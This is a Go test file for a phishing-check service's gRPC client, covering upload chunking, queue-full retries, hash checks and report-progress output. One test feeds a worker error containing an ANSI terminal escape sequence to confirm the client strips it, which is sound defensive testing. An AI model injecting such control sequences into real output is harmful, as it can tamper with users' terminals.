// fakeClient implements pb.PhishCheckServiceClient with no network.
type fakeClient struct {
	submit     *fakeSubmitStream
	submitCall int
	submitCtx  context.Context // the context SubmitEmail was opened with

	watchMsgs []*pb.WatchReportResponse
	watchErr  error // returned after watchMsgs instead of io.EOF, if set
	report    *pb.GetReportResponse
	reportErr error
}

func (c *fakeClient) SubmitEmail(ctx context.Context, _ ...grpc.CallOption) (grpc.ClientStreamingClient[pb.SubmitEmailRequest, pb.SubmitEmailResponse], error) {
	c.submitCall++
	c.submitCtx = ctx
	c.submit.reqs = nil // each call is a new upload
	return c.submit, nil
}

func (c *fakeClient) GetReport(context.Context, *pb.GetReportRequest, ...grpc.CallOption) (*pb.GetReportResponse, error) {
	return c.report, c.reportErr
}

func (c *fakeClient) WatchReport(context.Context, *pb.WatchReportRequest, ...grpc.CallOption) (grpc.ServerStreamingClient[pb.WatchReportResponse], error) {
	return &fakeWatchStream{msgs: c.watchMsgs, err: c.watchErr}, nil
}

// fakeSubmitStream records every message and, by default, answers like the
// real server: the SHA-256 and size of the bytes it received.
type fakeSubmitStream struct {
	grpc.ClientStream // nil; only the methods below are called

	reqs     []*pb.SubmitEmailRequest
	eofAfter int   // Send returns io.EOF once this many messages arrived (0 = never)
	sendErr  error // returned by every Send, if set
	closeErr error // returned by CloseAndRecv
	badSHA   bool  // reply with a wrong hash
	full     int   // CloseAndRecv answers "queue full" this many times first
}

func (s *fakeSubmitStream) Send(r *pb.SubmitEmailRequest) error {
	if s.sendErr != nil {
		return s.sendErr
	}
	if s.eofAfter > 0 && len(s.reqs) >= s.eofAfter {
		return io.EOF // what gRPC does once the server has aborted the stream
	}
	s.reqs = append(s.reqs, r)
	return nil
}

func (s *fakeSubmitStream) data() []byte {
	var b []byte
	for _, r := range s.reqs {
		b = append(b, r.GetData()...)
	}
	return b
}

func (s *fakeSubmitStream) CloseAndRecv() (*pb.SubmitEmailResponse, error) {
	if s.full > 0 {
		s.full--
		return nil, queueFullStatus(time.Millisecond)
	}
	if s.closeErr != nil {
		return nil, s.closeErr
	}
	d := s.data()
	sum := sha256.Sum256(d)
	resp := &pb.SubmitEmailResponse{JobId: "job-1", Sha256: hex.EncodeToString(sum[:]), SizeBytes: int64(len(d))}
	if s.badSHA {
		resp.Sha256 = strings.Repeat("0", 64)
	}
	return resp, nil
}

// queueFullStatus is the API's queue-full rejection (internal/api queueFull).
func queueFullStatus(retry time.Duration) error {
	st, err := status.New(codes.ResourceExhausted, "queue full, try again later").
		WithDetails(&errdetails.RetryInfo{RetryDelay: durationpb.New(retry)})
	if err != nil {
		panic(err)
	}
	return st.Err()
}

type fakeWatchStream struct {
	grpc.ClientStream
	msgs []*pb.WatchReportResponse
	err  error
}

func (s *fakeWatchStream) Recv() (*pb.WatchReportResponse, error) {
	if len(s.msgs) == 0 {
		if s.err != nil {
			return nil, s.err
		}
		return nil, io.EOF
	}
	m := s.msgs[0]
	s.msgs = s.msgs[1:]
	return m, nil
}

func writeFile(t *testing.T, name string, data []byte) string {
	t.Helper()
	p := filepath.Join(t.TempDir(), name)
	if err := os.WriteFile(p, data, 0o644); err != nil {
		t.Fatal(err)
	}
	return p
}

func TestSubmitFileChunking(t *testing.T) {
	// Sizes around the 64 KB boundary: the off-by-one cases for the
	// "handle n > 0 before io.EOF" logic.
	for _, size := range []int{1, chunkSize - 1, chunkSize, chunkSize + 1, 3*chunkSize + 17} {
		t.Run(strconv.Itoa(size), func(t *testing.T) {
			data := make([]byte, size)
			for i := range data {
				data[i] = byte(i * 7)
			}
			path := writeFile(t, "sample.eml", data)
			stream := &fakeSubmitStream{}
			resp, err := submitFile(context.Background(), &fakeClient{submit: stream}, path)
			if err != nil {
				t.Fatal(err)
			}
			if resp.GetSizeBytes() != int64(size) {
				t.Errorf("size = %d, want %d", resp.GetSizeBytes(), size)
			}
			wantChunks := (size + chunkSize - 1) / chunkSize
			if len(stream.reqs) != wantChunks {
				t.Errorf("sent %d messages, want %d", len(stream.reqs), wantChunks)
			}
			for i, r := range stream.reqs {
				if len(r.GetData()) > chunkSize {
					t.Errorf("message %d carries %d bytes, over the 64 KB contract", i, len(r.GetData()))
				}
				wantName := ""
				if i == 0 {
					wantName = "sample.eml" // base name only, never the local path
				}
				if r.GetFilename() != wantName {
					t.Errorf("message %d filename = %q, want %q", i, r.GetFilename(), wantName)
				}
			}
			if !bytes.Equal(stream.data(), data) {
				t.Error("bytes received differ from the file")
			}
		})
	}
}

func TestSubmitFileChunksAreNotReused(t *testing.T) {
	// gRPC forbids touching a message after Send. If submitFile reused one
	// buffer, every recorded chunk would alias the last read.
	data := append(bytes.Repeat([]byte("A"), chunkSize), bytes.Repeat([]byte("B"), chunkSize)...)
	stream := &fakeSubmitStream{}
	if _, err := submitFile(context.Background(), &fakeClient{submit: stream}, writeFile(t, "x.eml", data)); err != nil {
		t.Fatal(err)
	}
	if stream.reqs[0].GetData()[0] != 'A' {
		t.Error("first chunk was overwritten by the second: the read buffer is shared")
	}
}

func TestSubmitFileErrors(t *testing.T) {
	t.Run("empty file never opens a stream", func(t *testing.T) {
		c := &fakeClient{submit: &fakeSubmitStream{}}
		_, err := submitFile(context.Background(), c, writeFile(t, "empty.eml", nil))
		if err == nil || !strings.Contains(err.Error(), "is empty") || c.submitCall != 0 {
			t.Errorf("err=%v calls=%d", err, c.submitCall)
		}
	})
	t.Run("directory never opens a stream", func(t *testing.T) {
		c := &fakeClient{submit: &fakeSubmitStream{}}
		_, err := submitFile(context.Background(), c, t.TempDir())
		if err == nil || !strings.Contains(err.Error(), "submit-dir") || c.submitCall != 0 {
			t.Errorf("err=%v calls=%d", err, c.submitCall)
		}
	})
	t.Run("missing file", func(t *testing.T) {
		_, err := submitFile(context.Background(), &fakeClient{}, filepath.Join(t.TempDir(), "nope.eml"))
		if !errors.Is(err, os.ErrNotExist) {
			t.Errorf("got %v", err)
		}
	})
	t.Run("server aborts mid-upload: real status comes from CloseAndRecv", func(t *testing.T) {
		stream := &fakeSubmitStream{
			eofAfter: 1,
			closeErr: status.Error(codes.ResourceExhausted, "email exceeds 65536 byte limit"),
		}
		_, err := submitFile(context.Background(), &fakeClient{submit: stream}, writeFile(t, "big.eml", make([]byte, 3*chunkSize)))
		if err == nil || err.Error() != "email exceeds 65536 byte limit" {
			t.Errorf("got %v, want the server's ResourceExhausted message", err)
		}
	})
	t.Run("integrity mismatch is caught", func(t *testing.T) {
		stream := &fakeSubmitStream{badSHA: true}
		_, err := submitFile(context.Background(), &fakeClient{submit: stream}, writeFile(t, "x.eml", []byte("hello")))
		if err == nil || !strings.Contains(err.Error(), "integrity mismatch") {
			t.Errorf("got %v", err)
		}
	})
}

// gRPC keeps a client stream open until its context ends. On an early
// return, submitFile skips CloseAndRecv, so it must cancel the stream itself
// rather than leave it to the caller's (possibly minutes-long) context.
// Queue full: submitRetry resends the whole file until it is accepted. Any
// other error returns at once.
func TestSubmitRetry(t *testing.T) {
	data := bytes.Repeat([]byte("a"), chunkSize+5)
	path := writeFile(t, "a.eml", data)

	t.Run("retries queue full until accepted", func(t *testing.T) {
		c := &fakeClient{submit: &fakeSubmitStream{full: 2}}
		var resp *pb.SubmitEmailResponse
		var err error
		stderr := captureStderr(t, func() { resp, err = submitRetry(context.Background(), c, path) })
		if err != nil || resp.GetJobId() != "job-1" {
			t.Fatalf("got %v, %v; want job-1", resp, err)
		}
		if c.submitCall != 3 {
			t.Errorf("SubmitEmail called %d times, want 3", c.submitCall)
		}
		// The accepted upload carried the whole file, not only what was
		// left after the earlier attempts.
		if !bytes.Equal(c.submit.data(), data) {
			t.Error("the accepted upload is not the whole file")
		}
		if n := strings.Count(stderr, "queue full, waiting to retry"); n != 1 {
			t.Errorf("waiting line printed %d times, want once: %q", n, stderr)
		}
	})

	t.Run("other errors are not retried", func(t *testing.T) {
		c := &fakeClient{submit: &fakeSubmitStream{closeErr: status.Error(codes.ResourceExhausted, "email exceeds 10 byte limit")}}
		_, err := submitRetry(context.Background(), c, path)
		if err == nil || c.submitCall != 1 {
			t.Errorf("got %v after %d calls; want the error after 1", err, c.submitCall)
		}
	})

	t.Run("stops when ctx ends", func(t *testing.T) {
		c := &fakeClient{submit: &fakeSubmitStream{full: 1 << 30}}
		ctx, cancel := context.WithTimeout(context.Background(), 50*time.Millisecond)
		defer cancel()
		var err error
		captureStderr(t, func() { _, err = submitRetry(ctx, c, path) })
		var full *queueFullError
		if !errors.As(err, &full) || ctx.Err() == nil {
			t.Errorf("got %v with ctx %v; want queue full after ctx ended", err, ctx.Err())
		}
	})
}

func TestSubmitFileEndsStreamOnEarlyReturn(t *testing.T) {
	c := &fakeClient{submit: &fakeSubmitStream{sendErr: errors.New("marshal failed")}}
	_, err := submitFile(context.Background(), c, writeFile(t, "x.eml", []byte("hello")))
	if err == nil || !strings.Contains(err.Error(), "send chunk") {
		t.Fatalf("got %v", err)
	}
	if c.submitCtx == nil || c.submitCtx.Err() == nil {
		t.Error("stream context still live after submitFile returned: the stream leaks")
	}
}

func watchMsg(state pb.JobState, worker, errMsg string) *pb.WatchReportResponse {
	return &pb.WatchReportResponse{Status: &pb.JobStatus{State: state, WorkerId: worker, Error: errMsg}}
}

func TestWaitForReport(t *testing.T) {
	report := &pb.Report{JobId: "j1", Verdict: pb.Verdict_VERDICT_CLEAN}

	t.Run("done", func(t *testing.T) {
		c := &fakeClient{
			watchMsgs: []*pb.WatchReportResponse{
				watchMsg(pb.JobState_JOB_STATE_QUEUED, "", ""),
				watchMsg(pb.JobState_JOB_STATE_RUNNING, "w1", ""),
				watchMsg(pb.JobState_JOB_STATE_DONE, "w1", ""),
			},
			report: &pb.GetReportResponse{Report: report},
		}
		var progress bytes.Buffer
		got, err := waitForReport(context.Background(), c, "j1", &progress)
		if err != nil || got != report {
			t.Fatalf("got %v, %v", got, err)
		}
		if want := "QUEUED   -\nRUNNING  -         (w1)\nDONE     -\n"; progress.String() != want {
			t.Errorf("progress = %q, want %q", progress.String(), want)
		}
	})
	t.Run("failed: worker error is cleaned", func(t *testing.T) {
		c := &fakeClient{watchMsgs: []*pb.WatchReportResponse{
			watchMsg(pb.JobState_JOB_STATE_FAILED, "w1", "parse: bad header \x1b[2J"),
		}}
		_, err := waitForReport(context.Background(), c, "j1", io.Discard)
		if err == nil || !strings.Contains(err.Error(), `bad header \x1b[2J`) || strings.ContainsRune(err.Error(), '\x1b') {
			t.Errorf("got %q", err)
		}
	})
	t.Run("stream closed before a terminal state", func(t *testing.T) {
		c := &fakeClient{watchMsgs: []*pb.WatchReportResponse{watchMsg(pb.JobState_JOB_STATE_RUNNING, "w1", "")}}
		_, err := waitForReport(context.Background(), c, "j1", io.Discard)
		if err == nil || !strings.Contains(err.Error(), "JOB_STATE_RUNNING") {
			t.Errorf("got %v", err)
		}
	})
	t.Run("stream closed with no messages", func(t *testing.T) {
		_, err := waitForReport(context.Background(), &fakeClient{}, "j1", io.Discard)
		if err == nil || !strings.Contains(err.Error(), "JOB_STATE_UNSPECIFIED") {
			t.Errorf("got %v", err)
		}
	})
	t.Run("watch error", func(t *testing.T) {
		c := &fakeClient{watchErr: status.Error(codes.NotFound, "job j1 not found or expired")}
		_, err := waitForReport(context.Background(), c, "j1", io.Discard)
		if err == nil || err.Error() != "watch: job j1 not found or expired" {
			t.Errorf("got %v", err)
		}
	})
	t.Run("done but no report", func(t *testing.T) {
		c := &fakeClient{
			watchMsgs: []*pb.WatchReportResponse{watchMsg(pb.JobState_JOB_STATE_DONE, "w1", "")},
			report:    &pb.GetReportResponse{},
		}
		_, err := waitForReport(context.Background(), c, "j1", io.Discard)
		if err == nil || !strings.Contains(err.Error(), "no report") {
			t.Errorf("got %v", err)
		}
	})
}

// ---- timeline (§2.6 --wait progress) -------------------------------------------

func TestTimeline(t *testing.T) {
	base := time.Date(2026, 11, 22, 12, 0, 0, 0, time.UTC)
	at := func(d time.Duration) *timestamppb.Timestamp { return timestamppb.New(base.Add(d)) }
	st := func(s pb.JobState, worker string, attempts int32, started, finished *timestamppb.Timestamp) *pb.JobStatus {
		return &pb.JobStatus{State: s, WorkerId: worker, Attempts: attempts,
			SubmittedAt: at(0), StartedAt: started, FinishedAt: finished}
	}
	const (
		Q = pb.JobState_JOB_STATE_QUEUED
		R = pb.JobState_JOB_STATE_RUNNING
		D = pb.JobState_JOB_STATE_DONE
		F = pb.JobState_JOB_STATE_FAILED
	)

	tests := []struct {
		name     string
		statuses []*pb.JobStatus
		want     string
	}{
		{
			name: "every phase seen, sub-second offsets print as ms",
			statuses: []*pb.JobStatus{
				st(Q, "", 0, nil, nil),
				st(R, "w1", 1, at(300*time.Microsecond), nil),
				st(D, "w1", 1, at(300*time.Microsecond), at(1800*time.Microsecond)),
			},
			want: "QUEUED   0.0s\nRUNNING  +0.3ms    (w1)\nDONE     +1.8ms\n",
		},
		{
			// A fast job can be DONE before the first poll: the missed
			// phases are rebuilt from the timestamps.
			name:     "first status is already DONE",
			statuses: []*pb.JobStatus{st(D, "w1", 1, at(2*time.Second), at(3840*time.Millisecond))},
			want:     "QUEUED   0.0s\nRUNNING  +2.0s     (w1)\nDONE     +3.8s\n",
		},
		{
			// §2.4: the reclaimed attempt gets its own RUNNING line, which is
			// the crash-recovery evidence in the README screenshot.
			name: "reclaim prints a second RUNNING line",
			statuses: []*pb.JobStatus{
				st(R, "a", 1, at(1400*time.Microsecond), nil),
				st(R, "b", 2, at(60700*time.Millisecond), nil),
				st(D, "b", 2, at(60700*time.Millisecond), at(60702*time.Millisecond)),
			},
			want: "QUEUED   0.0s\nRUNNING  +1.4ms    (a)\nRUNNING  +60.7s    (b, attempt 2)\nDONE     +60.7s\n",
		},
		{
			// §2.5: three panics, then dead-lettered.
			name: "dead-lettered after three attempts",
			statuses: []*pb.JobStatus{
				st(R, "p", 1, at(time.Millisecond), nil),
				st(R, "p", 2, at(29500*time.Millisecond), nil),
				st(R, "p", 3, at(59500*time.Millisecond), nil),
				st(F, "p", 3, at(59500*time.Millisecond), at(89500*time.Millisecond)),
			},
			want: "QUEUED   0.0s\nRUNNING  +1.0ms    (p)\nRUNNING  +29.5s    (p, attempt 2)\n" +
				"RUNNING  +59.5s    (p, attempt 3)\nFAILED   +89.5s\n",
		},
		{
			// Clock skew between the API and worker hosts shows as negative.
			name:     "skew keeps the sign",
			statuses: []*pb.JobStatus{st(D, "w1", 1, at(-200*time.Millisecond), at(-150*time.Millisecond))},
			want:     "QUEUED   0.0s\nRUNNING  -200.0ms  (w1)\nDONE     -150.0ms\n",
		},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			var buf bytes.Buffer
			tl := &timeline{w: &buf}
			for _, s := range tt.statuses {
				tl.update(s)
			}
			if buf.String() != tt.want {
				t.Errorf("got:\n%s\nwant:\n%s", buf.String(), tt.want)
			}
		})
	}
}
